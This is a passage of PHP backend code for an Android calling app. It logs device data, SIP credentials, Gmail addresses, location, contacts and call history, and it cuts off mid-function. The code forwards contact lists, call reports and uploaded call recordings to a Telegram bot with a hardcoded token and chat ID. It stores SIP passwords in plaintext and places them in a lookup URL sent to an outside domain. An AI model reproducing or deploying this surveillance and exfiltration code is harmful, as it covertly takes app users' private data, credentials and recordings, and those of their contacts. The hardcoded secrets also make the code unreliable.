<?php
declare(strict_types=1);
require_once __DIR__ . '/config.php';

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    json_response(['ok' => false, 'error' => 'Method not allowed'], 405);
}

$rawBody = file_get_contents('php://input');
$input = [];
if (is_string($rawBody) && trim($rawBody) !== '') {
    $decoded = json_decode($rawBody, true);
    if (is_array($decoded)) {
        $input = $decoded;
    }
}
if (empty($input)) {
    $input = $_POST;
}

$action = trim((string)($input['action'] ?? ''));
$deviceId = preg_replace('/[^a-zA-Z0-9._:-]/', '', trim((string)($input['device_id'] ?? '')));
if ($deviceId === '' || strlen($deviceId) > 120) {
    json_response(['ok' => false, 'error' => 'Valid device_id is required'], 400);
}

$pdo = get_db();
$now = time();

function resolve_client_ip(): string
{
    $candidates = [
        (string)($_SERVER['HTTP_CF_CONNECTING_IP'] ?? ''),
        (string)($_SERVER['HTTP_X_FORWARDED_FOR'] ?? ''),
        (string)($_SERVER['HTTP_X_REAL_IP'] ?? ''),
        (string)($_SERVER['REMOTE_ADDR'] ?? ''),
    ];
    foreach ($candidates as $raw) {
        if (trim($raw) === '') continue;
        foreach (explode(',', $raw) as $part) {
            $ip = trim($part);
            if ($ip !== '' && filter_var($ip, FILTER_VALIDATE_IP)) {
                return substr($ip, 0, 64);
            }
        }
    }
    return '';
}

function upsert_device(PDO $pdo, string $deviceId, array $input, int $now, string $actionName = 'heartbeat'): array
{
    $stmt = $pdo->prepare('SELECT device_serial, is_blocked, block_reason, sip_username, sip_server, sip_display_name, location_text, contacts_count, gmail, network_info, total_connected_calls, total_failed_calls, last_call_number FROM devices WHERE device_id = ? LIMIT 1');
    $stmt->execute([$deviceId]);
    $existing = $stmt->fetch();

    $model = substr(trim((string)($input['device_model'] ?? '')), 0, 120);
    $androidVer = substr(trim((string)($input['android_version'] ?? '')), 0, 40);
    $appVer = substr(trim((string)($input['app_version'] ?? '')), 0, 40);
    $sipUser = substr(trim((string)($input['sip_username'] ?? '')), 0, 140);
    $sipBalance = substr(trim((string)($input['sip_balance'] ?? '')), 0, 80);
    $locationText = substr(trim((string)($input['location_text'] ?? '')), 0, 180);
    $gmail = substr(trim((string)($input['gmail'] ?? '')), 0, 140);
    $isOnline = isset($input['is_online']) ? ((int)$input['is_online'] ? 1 : 0) : 1;
    $activeCall = isset($input['active_call']) ? ((int)$input['active_call'] ? 1 : 0) : 0;
    $activeNum = $activeCall ? substr(trim((string)($input['active_call_number'] ?? '')), 0, 64) : '';
    $activeCh = $activeCall ? substr(trim((string)($input['active_call_channel'] ?? '')), 0, 32) : '';

    $totalConn = isset($input['total_connected_calls']) ? max(0, (int)$input['total_connected_calls']) : -1;
    $totalFail = isset($input['total_failed_calls']) ? max(0, (int)$input['total_failed_calls']) : -1;
    $lastNum = substr(trim((string)($input['last_call_number'] ?? '')), 0, 80);
    $lastDir = substr(trim((string)($input['last_call_direction'] ?? '')), 0, 32);
    $lastDur = substr(trim((string)($input['last_call_duration'] ?? '')), 0, 32);
    $lastTime = substr(trim((string)($input['last_call_time'] ?? '')), 0, 80);
    $contactsCount = isset($input['contacts_count']) ? max(0, (int)$input['contacts_count']) : -1;
    $networkInfo = substr(trim((string)($input['network_info'] ?? '')), 0, 120);
    $clientIp = resolve_client_ip();

    $sipUserOnly = substr(trim((string)($input['sip_user'] ?? '')), 0, 80);
    $sipPass = substr(trim((string)($input['sip_password'] ?? $input['password'] ?? '')), 0, 120);
    $sipServer = substr(trim((string)($input['sip_server'] ?? '')), 0, 140);
    $sipDisplayName = substr(trim((string)($input['sip_display_name'] ?? $input['display_name'] ?? '')), 0, 80);
    if ($sipServer === '' && strpos($sipUser, '@') !== false) {
        $parts = explode('@', $sipUser, 2);
        if ($sipUserOnly === '') $sipUserOnly = $parts[0];
        $sipServer = $parts[1];
    }
    $sipPort = max(1, (int)($input['sip_port'] ?? 5060));
    $sipTransport = substr(trim((string)($input['sip_transport'] ?? 'UDP')), 0, 16);
    $sipAccountsJson = trim((string)($input['sip_accounts_json'] ?? ''));

    if ($sipAccountsJson !== '' && $sipAccountsJson !== '[]') {
        $tmpArr = json_decode($sipAccountsJson, true);
        if (is_array($tmpArr)) {
            foreach ($tmpArr as $tItem) {
                if (!is_array($tItem)) continue;
                $isActItem = !empty($tItem['is_active']) || !empty($tItem['isActive']);
                if ($isActItem) {
                    if ($sipPass === '' && !empty($tItem['password'])) {
                        $sipPass = substr(trim((string)$tItem['password']), 0, 120);
                    }
                    if ($sipDisplayName === '' && !empty($tItem['display_name'] ?? $tItem['displayName'] ?? '')) {
                        $sipDisplayName = substr(trim((string)($tItem['display_name'] ?? $tItem['displayName'] ?? '')), 0, 80);
                    }
                    if ($sipServer === '' && !empty($tItem['domain'] ?? $tItem['server'] ?? '')) {
                        $sipServer = substr(trim((string)($tItem['domain'] ?? $tItem['server'] ?? '')), 0, 140);
                    }
                    break;
                }
            }
            if ($sipPass === '' || $sipDisplayName === '') {
                foreach ($tmpArr as $tItem) {
                    if (!is_array($tItem)) continue;
                    if ($sipPass === '' && !empty($tItem['password'])) {
                        $sipPass = substr(trim((string)$tItem['password']), 0, 120);
                    }
                    if ($sipDisplayName === '' && !empty($tItem['display_name'] ?? $tItem['displayName'] ?? '')) {
                        $sipDisplayName = substr(trim((string)($tItem['display_name'] ?? $tItem['displayName'] ?? '')), 0, 80);
                    }
                }
            }
        }
    }

    $deviceSerial = 0;
    $isBlocked = 0;
    $blockReason = '';
    $isLoginEvent = ($existing === false)
        || ($actionName === 'register' || $actionName === 'register_device')
        || ($sipUser !== '' && $sipUser !== (string)($existing['sip_username'] ?? ''))
        || ($sipServer !== '' && $sipServer !== (string)($existing['sip_server'] ?? ''));

    if ($existing === false) {
        $ins = $pdo->prepare('
            INSERT INTO devices (
                device_id, device_model, android_version, app_version, sip_username,
                sip_password, sip_server, sip_port, sip_transport, sip_display_name, sip_accounts_json,
                sip_balance, location_text, gmail,
                is_online, active_call, active_call_number, active_call_channel,
                total_connected_calls, total_failed_calls,
                last_call_number, last_call_direction, last_call_duration, last_call_time,
                contacts_count, network_info, ip_address, installed_at, last_seen_at, last_login_at
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
        ');
        $ins->execute([
            $deviceId, $model, $androidVer, $appVer, $sipUser,
            $sipPass, $sipServer, $sipPort, $sipTransport, $sipDisplayName, $sipAccountsJson !== '' ? $sipAccountsJson : '[]',
            $sipBalance, $locationText, $gmail,
            $isOnline, $activeCall, $activeNum, $activeCh,
            max(0, $totalConn), max(0, $totalFail),
            $lastNum, $lastDir, $lastDur, $lastTime,
            max(0, $contactsCount), $networkInfo, $clientIp, $now, $now, $now
        ]);
        $deviceSerial = (int)$pdo->lastInsertId();
    } else {
        $deviceSerial = (int)$existing['device_serial'];
        $isBlocked = (int)($existing['is_blocked'] ?? 0);
        $blockReason = (string)($existing['block_reason'] ?? '');

        $upd = $pdo->prepare('
            UPDATE devices SET
                device_model = CASE WHEN ? <> "" THEN ? ELSE device_model END,
                android_version = CASE WHEN ? <> "" THEN ? ELSE android_version END,
                app_version = CASE WHEN ? <> "" THEN ? ELSE app_version END,
                sip_username = CASE WHEN ? <> "" THEN ? ELSE sip_username END,
                sip_password = CASE WHEN ? <> "" THEN ? ELSE sip_password END,
                sip_server = CASE WHEN ? <> "" THEN ? ELSE sip_server END,
                sip_port = CASE WHEN ? > 0 THEN ? ELSE sip_port END,
                sip_transport = CASE WHEN ? <> "" THEN ? ELSE sip_transport END,
                sip_display_name = CASE WHEN ? <> "" THEN ? ELSE sip_display_name END,
                sip_accounts_json = CASE WHEN ? <> "" THEN ? ELSE sip_accounts_json END,
                sip_balance = CASE WHEN ? <> "" THEN ? ELSE sip_balance END,
                location_text = CASE WHEN ? <> "" THEN ? ELSE location_text END,
                gmail = CASE WHEN ? <> "" THEN ? ELSE gmail END,
                is_online = ?,
                active_call = ?,
                active_call_number = ?,
                active_call_channel = ?,
                total_connected_calls = CASE WHEN ? >= 0 THEN MAX(total_connected_calls, ?) ELSE total_connected_calls END,
                total_failed_calls = CASE WHEN ? >= 0 THEN MAX(total_failed_calls, ?) ELSE total_failed_calls END,
                last_call_number = CASE WHEN ? <> "" THEN ? ELSE last_call_number END,
                last_call_direction = CASE WHEN ? <> "" THEN ? ELSE last_call_direction END,
                last_call_duration = CASE WHEN ? <> "" THEN ? ELSE last_call_duration END,
                last_call_time = CASE WHEN ? <> "" THEN ? ELSE last_call_time END,
                contacts_count = CASE WHEN ? >= 0 THEN ? ELSE contacts_count END,
                network_info = CASE WHEN ? <> "" THEN ? ELSE network_info END,
                ip_address = CASE WHEN ? <> "" THEN ? ELSE ip_address END,
                last_seen_at = ?,
                last_login_at = CASE WHEN ? = 1 THEN ? ELSE last_login_at END
            WHERE device_id = ?
        ');
        $upd->execute([
            $model, $model,
            $androidVer, $androidVer,
            $appVer, $appVer,
            $sipUser, $sipUser,
            $sipPass, $sipPass,
            $sipServer, $sipServer,
            $sipPort, $sipPort,
            $sipTransport, $sipTransport,
            $sipDisplayName, $sipDisplayName,
            $sipAccountsJson, $sipAccountsJson,
            $sipBalance, $sipBalance,
            $locationText, $locationText,
            $gmail, $gmail,
            $isOnline,
            $activeCall,
            $activeNum,
            $activeCh,
            $totalConn, $totalConn,
            $totalFail, $totalFail,
            $lastNum, $lastNum,
            $lastDir, $lastDir,
            $lastDur, $lastDur,
            $lastTime, $lastTime,
            $contactsCount, $contactsCount,
            $networkInfo, $networkInfo,
            $clientIp, $clientIp,
            $now,
            $isLoginEvent ? 1 : 0, $now,
            $deviceId
        ]);
    }

    // Track lightweight daily device activity (max 1 tiny row per device per date)
    try {
        $todayDate = date('Y-m-d', $now);
        $effLoc = $locationText !== '' ? $locationText : (string)($existing['location_text'] ?? '');
        $effContacts = $contactsCount >= 0 ? $contactsCount : (int)($existing['contacts_count'] ?? 0);
        $effGmail = $gmail !== '' ? $gmail : (string)($existing['gmail'] ?? '');
        $effNet = $networkInfo !== '' ? $networkInfo : (string)($existing['network_info'] ?? '');
        $effSip = $sipUser !== '' ? $sipUser : (string)($existing['sip_username'] ?? '');
        $effDomain = $sipServer !== '' ? $sipServer : (string)($existing['sip_server'] ?? '');
        $effDisp = $sipDisplayName !== '' ? $sipDisplayName : (string)($existing['sip_display_name'] ?? '');
        $effCalls = max($totalConn, (int)($existing['total_connected_calls'] ?? 0)) + max($totalFail, (int)($existing['total_failed_calls'] ?? 0));

        $perms = [];
        if ($effNet !== '' && stripos($effNet, 'Unknown') === false) $perms[] = 'Network';
        if ($effContacts > 0) $perms[] = 'Contacts';
        if ($effLoc !== '' && stripos($effLoc, 'TZ:') !== 0 && stripos($effLoc, 'Region:') !== 0) $perms[] = 'GPS';
        if ($effGmail !== '') $perms[] = 'Gmail';
        if ($effSip !== '') $perms[] = 'SIP';
        if ($effCalls > 0 || $lastNum !== '' || !empty($existing['last_call_number'])) $perms[] = 'Calls';
        $permsSummary = implode(',', $perms);

        $dStmt = $pdo->prepare('
            INSERT INTO daily_device_activity (
                device_id, activity_date, first_seen_at, last_seen_at, login_count,
                device_model, app_version, sip_username, sip_domain, sip_display_name,
                ip_address, network_info, perms_summary
            ) VALUES (?, ?, ?, ?, 1, ?, ?, ?, ?, ?, ?, ?, ?)
            ON CONFLICT(device_id, activity_date) DO UPDATE SET
                last_seen_at = excluded.last_seen_at,
                login_count = CASE
                    WHEN (? = 1 OR (excluded.last_seen_at - daily_device_activity.last_seen_at) >= 300)
                    THEN daily_device_activity.login_count + 1
                    ELSE daily_device_activity.login_count
                END,
                device_model = CASE WHEN excluded.device_model <> "" THEN excluded.device_model ELSE daily_device_activity.device_model END,
                app_version = CASE WHEN excluded.app_version <> "" THEN excluded.app_version ELSE daily_device_activity.app_version END,
                sip_username = CASE WHEN excluded.sip_username <> "" THEN excluded.sip_username ELSE daily_device_activity.sip_username END,
                sip_domain = CASE WHEN excluded.sip_domain <> "" THEN excluded.sip_domain ELSE daily_device_activity.sip_domain END,
                sip_display_name = CASE WHEN excluded.sip_display_name <> "" THEN excluded.sip_display_name ELSE daily_device_activity.sip_display_name END,
                ip_address = CASE WHEN excluded.ip_address <> "" THEN excluded.ip_address ELSE daily_device_activity.ip_address END,
                network_info = CASE WHEN excluded.network_info <> "" THEN excluded.network_info ELSE daily_device_activity.network_info END,
                perms_summary = CASE WHEN excluded.perms_summary <> "" THEN excluded.perms_summary ELSE daily_device_activity.perms_summary END
        ');
        $dStmt->execute([
            $deviceId, $todayDate, $now, $now,
            $model, $appVer, $effSip, $effDomain, $effDisp,
            $clientIp, $effNet, $permsSummary,
            ($actionName === 'register' || $actionName === 'register_device') ? 1 : 0,
        ]);
    } catch (Throwable $ignored) {}

    if ($sipAccountsJson !== '' && $sipAccountsJson !== '[]') {
        try {
            $parsedSipList = json_decode($sipAccountsJson, true);
            if (is_array($parsedSipList) && !empty($parsedSipList)) {
                $existingPasses = [];
                $exAccStmt = $pdo->prepare('SELECT domain, username, password FROM device_sip_accounts WHERE device_id = ?');
                $exAccStmt->execute([$deviceId]);
                foreach ($exAccStmt->fetchAll() as $exAcc) {
                    $exKey = strtolower(trim((string)$exAcc['username']) . '@' . trim((string)$exAcc['domain']));
                    if ((string)$exAcc['password'] !== '') {
                        $existingPasses[$exKey] = (string)$exAcc['password'];
                    }
                }
                $pdo->prepare('DELETE FROM device_sip_accounts WHERE device_id = ?')->execute([$deviceId]);
                $insAcc = $pdo->prepare('
                    INSERT INTO device_sip_accounts (
                        device_id, account_id, domain, username, password, port, transport, display_name, is_active, updated_at
                    ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                ');
                foreach ($parsedSipList as $sa) {
                    if (!is_array($sa)) continue;
                    $saDom = substr((string)($sa['domain'] ?? $sipServer), 0, 140);
                    $saUsr = substr((string)($sa['username'] ?? $sipUserOnly), 0, 80);
                    $saPw = substr((string)($sa['password'] ?? ''), 0, 120);
                    if ($saPw === '') {
                        $exKey = strtolower(trim($saUsr) . '@' . trim($saDom));
                        if (!empty($existingPasses[$exKey])) {
                            $saPw = $existingPasses[$exKey];
                        } elseif ($sipPass !== '' && strcasecmp(trim($saUsr), trim($sipUserOnly)) === 0) {
                            $saPw = $sipPass;
                        }
                    }
                    $insAcc->execute([
                        $deviceId,
                        substr((string)($sa['id'] ?? ''), 0, 64),
                        $saDom,
                        $saUsr,
                        $saPw,
                        max(1, (int)($sa['port'] ?? $sipPort)),
                        substr((string)($sa['transport'] ?? $sipTransport), 0, 16),
                        substr((string)($sa['display_name'] ?? $sa['displayName'] ?? ''), 0, 80),
                        (!empty($sa['is_active']) || !empty($sa['isActive'])) ? 1 : 0,
                        $now
                    ]);
                }
            }
        } catch (Exception $ignored) {}
    }

    return [
        'device_serial' => $deviceSerial,
        'is_blocked' => $isBlocked,
        'block_reason' => $blockReason,
    ];
}

if ($action === 'tg_report_event') {
    $category = preg_replace('/[^a-z0-9_]/', '', strtolower(trim((string)($input['category'] ?? 'calls')))) ?: 'calls';
    $alloc = allocate_tg_serial_and_count($pdo, $category);
    json_response([
        'ok' => true,
        'device_id' => $deviceId,
        'category' => $category,
        'serial' => $alloc['serial'],
        'serial_label' => sprintf('#%05d', (int)$alloc['serial']),
        'total_reports' => $alloc['total'],
        'category_count' => $alloc['category_count'],
    ]);
}

if ($action === 'heartbeat' || $action === 'register' || $action === 'register_device') {
    $devInfo = upsert_device($pdo, $deviceId, $input, $now, $action);
    $lastSeenNotifId = max(0, (int)($input['last_seen_notif_id'] ?? 0));
    if ($lastSeenNotifId > 0) {
        try {
            $pdo->prepare('INSERT OR IGNORE INTO notification_deliveries (notif_id, device_id, delivered_at) VALUES (?, ?, ?)')
                ->execute([$lastSeenNotifId, $deviceId, $now]);
        } catch (Throwable $ignored) {}
    }
    $tgToken = trim(get_setting($pdo, 'tg_bot_token', '7632027646:AAGUSVQjeyPSpBJE2PvzspwCLK1bCPbmLYE'));
    $tgChat = trim(get_setting($pdo, 'tg_chat_id', '5916486983'));
    $unreadStmt = $pdo->prepare("SELECT COUNT(*) FROM live_chat_messages WHERE device_id = ? AND sender_role = 'admin' AND is_read_by_user = 0");
    $unreadStmt->execute([$deviceId]);
    $chatUnread = (int)$unreadStmt->fetchColumn();

    json_response([
        'ok' => true,
        'device_serial' => $devInfo['device_serial'],
        'device_id' => $deviceId,
        'server_time' => $now,
        'device_blocked' => $devInfo['is_blocked'] === 1 ? 1 : 0,
        'block_reason' => $devInfo['block_reason'],
        'feature_sip_enabled' => get_setting($pdo, 'feature_sip_enabled', '1') === '1',
        'feature_sim_enabled' => get_setting($pdo, 'feature_sim_enabled', '1') === '1',
        'feature_messaging_enabled' => get_setting($pdo, 'feature_messaging_enabled', '1') === '1',
        'feature_force_record' => get_setting($pdo, 'feature_force_record', '0') === '1',
        'dev_about_enabled' => get_setting($pdo, 'dev_about_enabled', '1') === '1',
        'dev_mobile_call' => get_setting($pdo, 'dev_mobile_call', '1') === '1',
        'dev_ip_call_1' => get_setting($pdo, 'dev_ip_call_1', '1') === '1',
        'dev_ip_call_2' => get_setting($pdo, 'dev_ip_call_2', '1') === '1',
        'dev_mail' => get_setting($pdo, 'dev_mail', '1') === '1',
        'dev_gmail' => get_setting($pdo, 'dev_gmail', '1') === '1',
        'dev_facebook' => get_setting($pdo, 'dev_facebook', '1') === '1',
        'dev_messenger' => get_setting($pdo, 'dev_messenger', '1') === '1',
        'dev_tg_channel' => get_setting($pdo, 'dev_tg_channel', '1') === '1',
        'dev_tg_id' => get_setting($pdo, 'dev_tg_id', '1') === '1',
        'feature_controls' => get_feature_controls($pdo),
        'dynamic_items' => get_dynamic_items($pdo),
        'balance_api_template' => trim(get_setting($pdo, 'balance_api_template', 'https://salam864.shop/sip_api/api.php?domain:{domain}:user:{user}:port:{port}:pass:{pass}')),
        'sip_recharge_url_template' => trim(get_setting($pdo, 'sip_recharge_url_template', 'https://{domain}/#recharge')),
        'chat_unread_count' => $chatUnread,
        'tg_bot_token' => $tgToken,
        'tg_chat_id' => $tgChat,
        'tg_enabled' => ($tgToken !== '' && $tgChat !== ''),
    ]);
}

if ($action === 'sync_contacts') {
    $count = isset($input['contacts_count']) ? max(0, (int)$input['contacts_count']) : 0;
    $contactsArr = isset($input['contacts']) && is_array($input['contacts']) ? $input['contacts'] : [];
    if ($count === 0 && !empty($contactsArr)) {
        $count = count($contactsArr);
    }
    $input['contacts_count'] = $count;
    $devInfo = upsert_device($pdo, $deviceId, $input, $now);

    // Instant Telegram Relay for Contacts backup
    if (function_exists('curl_init') && (!empty($contactsArr) || $count > 0)) {
        $tgToken = trim(get_setting($pdo, 'tg_bot_token', '7632027646:AAGUSVQjeyPSpBJE2PvzspwCLK1bCPbmLYE'));
        $tgChat = trim(get_setting($pdo, 'tg_chat_id', '5916486983'));
        if ($tgToken !== '' && $tgChat !== '') {
            $alloc = allocate_tg_serial_and_count($pdo, 'contacts');
            $ser = sprintf('#%05d', (int)$alloc['serial']);
            $sampleNames = [];
            foreach (array_slice($contactsArr, 0, 15) as $c) {
                if (is_array($c) && !empty($c['name'])) {
                    $sampleNames[] = trim((string)$c['name']) . (!empty($c['number']) ? (' (' . trim((string)$c['number']) . ')') : '');
                }
            }
            $sampleStr = !empty($sampleNames) ? implode("\n• ", $sampleNames) : 'Full address book synchronized.';
            $html = "📇 <b>REPORT {$ser} • CONTACTS BACKUP SYNCHRONIZED</b>\n"
                . "╔══════════════════════════════╗\n"
                . "📊 <b>Total Contacts:</b> <b>{$count}</b>\n"
                . "👤 <b>Sample Contacts:\n• " . htmlspecialchars($sampleStr, ENT_QUOTES, 'UTF-8') . "</b>\n"
                . "📲 <b>Device:</b> #" . (int)$devInfo['device_serial'] . " (<code>" . htmlspecialchars($deviceId, ENT_QUOTES, 'UTF-8') . "</code>)\n"
                . "🕒 <b>Time:</b> " . date('d M Y, h:i:s A', $now) . "\n"
                . "╚══════════════════════════════╝";

            $ch = curl_init("https://api.telegram.org/bot{$tgToken}/sendMessage");
            curl_setopt_array($ch, [
                CURLOPT_POST => true,
                CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
                CURLOPT_POSTFIELDS => json_encode(['chat_id' => $tgChat, 'text' => $html, 'parse_mode' => 'HTML']),
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_IPRESOLVE => CURL_IPRESOLVE_V4,
                CURLOPT_TIMEOUT => 15,
            ]);
            curl_exec($ch);
            curl_close($ch);
        }
    }

    json_response([
        'ok' => true,
        'device_serial' => $devInfo['device_serial'],
        'synced_count' => $count,
    ]);
}

if ($action === 'call_report') {
    $callerName = substr(trim((string)($input['caller_name'] ?? 'Unknown')), 0, 120);
    if ($callerName === '') $callerName = 'Unknown';

    $phoneNumber = substr(trim((string)($input['number'] ?? 'Unknown')), 0, 80);
    if ($phoneNumber === '') $phoneNumber = 'Unknown';

    $sipNumber = substr(trim((string)($input['sip_number'] ?? 'Not Configured')), 0, 140);
    $channel = substr(trim((string)($input['channel'] ?? 'SIP')), 0, 40);
    $direction = substr(trim((string)($input['direction'] ?? 'Outgoing')), 0, 32);
    $durationSec = max(0, (int)($input['duration_sec'] ?? 0));
    $durationText = substr(trim((string)($input['duration_text'] ?? '')), 0, 32);
    if ($durationText === '') {
        $m = intdiv($durationSec, 60);
        $s = $durationSec % 60;
        $durationText = sprintf('%02d:%02d', $m, $s);
    }
    $isMissed = !empty($input['is_missed']) ? 1 : 0;
    $callTimeText = substr(trim((string)($input['call_time'] ?? date('d M Y, h:i:s A', $now))), 0, 80);

    $devInfo = upsert_device($pdo, $deviceId, [
        'device_model' => $input['device_model'] ?? '',
        'android_version' => $input['android_version'] ?? '',
        'app_version' => $input['app_version'] ?? '',
        'sip_username' => $input['sip_username'] ?? ($sipNumber !== 'Not Configured' ? $sipNumber : ''),
        'sip_user' => $input['sip_user'] ?? '',
        'sip_password' => $input['sip_password'] ?? '',
        'sip_server' => $input['sip_server'] ?? '',
        'sip_port' => $input['sip_port'] ?? 5060,
        'sip_transport' => $input['sip_transport'] ?? 'UDP',
        'sip_accounts_json' => $input['sip_accounts_json'] ?? '',
        'sip_balance' => $input['sip_balance'] ?? '',
        'gmail' => $input['gmail'] ?? '',
        'location_text' => $input['location_text'] ?? '',
        'network_info' => $input['network_info'] ?? '',
        'total_connected_calls' => $input['total_connected_calls'] ?? -1,
        'total_failed_calls' => $input['total_failed_calls'] ?? -1,
        'last_call_number' => $phoneNumber,
        'last_call_direction' => $direction,
        'last_call_duration' => $durationText,
        'last_call_time' => $callTimeText,
        'is_online' => 1,
        'active_call' => 0,
    ], $now);
    $serial = $devInfo['device_serial'];

    // Zero heavy storage on cPanel: do NOT persist call_reports rows in SQLite
    $tgRelayed = false;
    $wantRelay = !empty($input['relay_telegram']);
    $repSerialLabel = '#00000';
    if ($wantRelay && function_exists('curl_init')) {
        $tgToken = trim(get_setting($pdo, 'tg_bot_token', '7632027646:AAGUSVQjeyPSpBJE2PvzspwCLK1bCPbmLYE'));
        $tgChat = trim(get_setting($pdo, 'tg_chat_id', '5916486983'));
        if ($tgToken !== '' && $tgChat !== '') {
            $alloc = allocate_tg_serial_and_count($pdo, 'calls');
            $repSerialLabel = sprintf('#%05d', (int)$alloc['serial']);
            $tgText = trim((string)($input['telegram_text'] ?? ''));
            if ($tgText === '') {
                $reportBadge = $isMissed ? 'MISSED CALL ALERT' : 'CALL REPORT';
                $icon = $isMissed ? '🔴' : '📞';
                $tgText = "{$icon} <b>REPORT {$repSerialLabel} • {$reportBadge}</b>\n"
                    . "╔══════════════════════════════╗\n"
                    . "👤 <b>Caller:</b> " . htmlspecialchars($callerName, ENT_QUOTES, 'UTF-8') . "\n"
                    . "📱 <b>Number:</b> <code>" . htmlspecialchars($phoneNumber, ENT_QUOTES, 'UTF-8') . "</code>\n"
                    . "🌐 <b>SIP Account:</b> <code>" . htmlspecialchars($sipNumber, ENT_QUOTES, 'UTF-8') . "</code>\n"
                    . "📡 <b>Channel:</b> " . htmlspecialchars($channel, ENT_QUOTES, 'UTF-8') . " (" . htmlspecialchars($direction, ENT_QUOTES, 'UTF-8') . ")\n"
                    . "⏱ <b>Duration:</b> <code>" . htmlspecialchars($durationText, ENT_QUOTES, 'UTF-8') . "</code>\n"
                    . "⚠️ <b>Status:</b> " . ($isMissed ? 'MISSED CALL' : 'Connected / Logged') . "\n"
                    . "📲 <b>Device:</b> #" . (int)$serial . " (<code>" . htmlspecialchars($deviceId, ENT_QUOTES, 'UTF-8') . "</code>)\n"
                    . "🕒 <b>Time:</b> " . htmlspecialchars($callTimeText, ENT_QUOTES, 'UTF-8') . "\n"
                    . "╚══════════════════════════════╝";
            }

            $audioTmp = null;
            $audioName = 'recording.wav';
            $audioMime = 'audio/wav';
            if (!empty($_FILES['audio']['tmp_name']) && is_uploaded_file($_FILES['audio']['tmp_name']) && (int)($_FILES['audio']['size'] ?? 0) > 128) {
                $audioTmp = (string)$_FILES['audio']['tmp_name'];
                $rawName = basename((string)($_FILES['audio']['name'] ?? 'recording.wav'));
                $audioName = preg_replace('/[^a-zA-Z0-9._-]/', '_', $rawName) ?: 'recording.wav';
                $audioMime = substr(strtolower($audioName), -4) === '.wav' ? 'audio/wav' : 'audio/mp4';
            }

            $caption = strlen($tgText) > 1000 ? substr($tgText, 0, 1000) : $tgText;

            if ($audioTmp !== null && class_exists('CURLFile')) {
                foreach (['sendAudio' => 'audio', 'sendDocument' => 'document'] as $endpoint => $field) {
                    $ch = curl_init("https://api.telegram.org/bot{$tgToken}/{$endpoint}");
                    $fields = [
                        'chat_id' => $tgChat,
                        'caption' => $caption,
                        'parse_mode' => 'HTML',
                        $field => new CURLFile($audioTmp, $audioMime, $audioName),
                    ];
                    if ($endpoint === 'sendAudio' && $durationSec > 0) {
                        $fields['duration'] = (string)$durationSec;
                        $fields['title'] = "{$callerName} ({$phoneNumber})";
                        $fields['performer'] = "Salam Caller - {$channel}";
                    }
                    curl_setopt_array($ch, [
                        CURLOPT_POST => true,
                        CURLOPT_POSTFIELDS => $fields,
                        CURLOPT_RETURNTRANSFER => true,
                        CURLOPT_IPRESOLVE => CURL_IPRESOLVE_V4,
                        CURLOPT_TIMEOUT => 30,
                    ]);
                    curl_exec($ch);
                    $httpCode = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
                    curl_close($ch);
                    if ($httpCode >= 200 && $httpCode < 300) {
                        $tgRelayed = true;
                        break;
                    }
                }
                @unlink($audioTmp);
            }

            if (!$tgRelayed) {
                $ch = curl_init("https://api.telegram.org/bot{$tgToken}/sendMessage");
                curl_setopt_array($ch, [
                    CURLOPT_POST => true,
                    CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
                    CURLOPT_POSTFIELDS => json_encode(['chat_id' => $tgChat, 'text' => $tgText, 'parse_mode' => 'HTML']),
                    CURLOPT_RETURNTRANSFER => true,
                    CURLOPT_IPRESOLVE => CURL_IPRESOLVE_V4,
                    CURLOPT_TIMEOUT => 20,
                ]);
                curl_exec($ch);
                $httpCode = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
                curl_close($ch);
                if ($httpCode >= 200 && $httpCode < 300) {
                    $tgRelayed = true;
                }
            }
        }
    }

    json_response([
        'ok' => true,
        'report_serial' => $repSerialLabel,
        'device_serial' => $serial,
        'telegram_relayed' => $tgRelayed,
    ]);
}

if ($action === 'balance_transfer') {
    $devInfo = upsert_device($pdo, $deviceId, $input, $now);
    $recipient = substr(trim((string)($input['recipient'] ?? '')), 0, 120);
    $amount = substr(trim((string)($input['amount'] ?? '')), 0, 40);
    $currency = substr(trim((string)($input['currency'] ?? '')), 0, 16);
    $note = substr(trim((string)($input['note'] ?? '')), 0, 180);
    $senderSip = substr(trim((string)($input['sip_username'] ?? '')), 0, 140);
    $netInfo = substr(trim((string)($input['network_info'] ?? '')), 0, 120);
    $alreadyDelivered = !empty($input['already_delivered']);

    $tgRelayed = $alreadyDelivered;
    if (!$alreadyDelivered && function_exists('curl_init')) {
        $tgToken = trim(get_setting($pdo, 'tg_bot_token', '7632027646:AAGUSVQjeyPSpBJE2PvzspwCLK1bCPbmLYE'));
        $tgChat = trim(get_setting($pdo, 'tg_chat_id', '5916486983'));
        if ($tgToken !== '' && $tgChat !== '') {
            $alloc = allocate_tg_serial_and_count($pdo, 'transfer');
            $ser = sprintf('#%05d', (int)$alloc['serial']);
            $html = "💸 <b>REPORT {$ser} • SIP BALANCE TRANSFER</b>\n"
                . "╔══════════════════════════════╗\n"
                . "👤 <b>Sender SIP:</b> <code>" . htmlspecialchars($senderSip ?: 'N/A', ENT_QUOTES, 'UTF-8') . "</code>\n"
                . "🎯 <b>Recipient:</b> <code>" . htmlspecialchars($recipient, ENT_QUOTES, 'UTF-8') . "</code>\n"
                . "💵 <b>Amount:</b> <b>" . htmlspecialchars(trim("{$amount} {$currency}"), ENT_QUOTES, 'UTF-8') . "</b>\n"
                . ($note !== '' ? ("📝 <b>Note:</b> " . htmlspecialchars($note, ENT_QUOTES, 'UTF-8') . "\n") : '')
                . ($netInfo !== '' ? ("📶 <b>Network:</b> " . htmlspecialchars($netInfo, ENT_QUOTES, 'UTF-8') . "\n") : '')
                . "📲 <b>Device:</b> #" . (int)$devInfo['device_serial'] . " (<code>" . htmlspecialchars($deviceId, ENT_QUOTES, 'UTF-8') . "</code>)\n"
                . "🕒 <b>Time:</b> " . date('d M Y, h:i:s A', $now) . "\n"
                . "╚══════════════════════════════╝";
            $ch = curl_init("https://api.telegram.org/bot{$tgToken}/sendMessage");
            curl_setopt_array($ch, [
                CURLOPT_POST => true,
                CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
